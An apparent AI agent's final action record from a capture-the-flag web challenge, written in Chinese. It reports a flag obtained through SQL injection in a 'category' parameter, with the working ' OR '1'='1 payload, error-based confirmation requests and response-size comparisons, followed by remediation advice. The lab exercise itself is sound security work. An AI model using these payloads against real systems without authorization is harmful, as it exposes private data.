# Action Call Record

## Action

- Name: directly_answer
- Human Readable Thought: 

## Params

```json
{"@action":"directly_answer","answer_payload":"## 结果\n\n**flag：`flag{7b228415-018a-4446-ad84-66153396e7c6}`**\n\n- 位置：`/` 页面中隐藏文章 **SECRET POST**（Category: Secret）正文内 `\u003cFLAG\u003e...\u003c/FLAG\u003e`\n- 获取方式：`GET /?category=%27+OR+%271%27%3D%271`（即 `category=' OR '1'='1`）\n\n## 漏洞：category 参数 SQL 注入（CWE-89，Critical）\n\n| 项 | 观测 |\n|---|---|\n| 注入点 | `GET /?category=` → `/var/www/html/index.php`，拼接形态 `... WHERE category = '$category' ORDER BY created_at DESC` |\n| 报错验证 | `?category=Secret%27` → 页面回显 `Error in query: You have an error in your SQL syntax; ... near ''Secret'' ORDER BY created_at DESC' at line 1` |\n| 基线对照 | `?category=Nature` → 2771 bytes，仅 3 篇 Nature；`?category=secret` → 1515 bytes，`No posts found.`；`?category=Secret` → 5630 bytes 全量文章 |\n| 利用结果 | 布尔恒真后 200 / 6352 bytes，返回全部 13 篇，含 Secret 分类隐藏文章 |\n\n## 处置\n\n- 证据已沉淀：`sqli-category-secret-flag`\n- 风险已上报风险库：`[CRITICAL] SQL Injection in category parameter`（risk_hash `c200d60c52616f2a151788c5a1681bf6`）\n- 修复建议：PDO/MySQLi 预处理绑定 category；对 category 做白名单；关闭 `display_errors`；敏感分类改用服务端鉴权而非查询条件隐藏","identifier":"deliver_flag_sqli_result"}
```

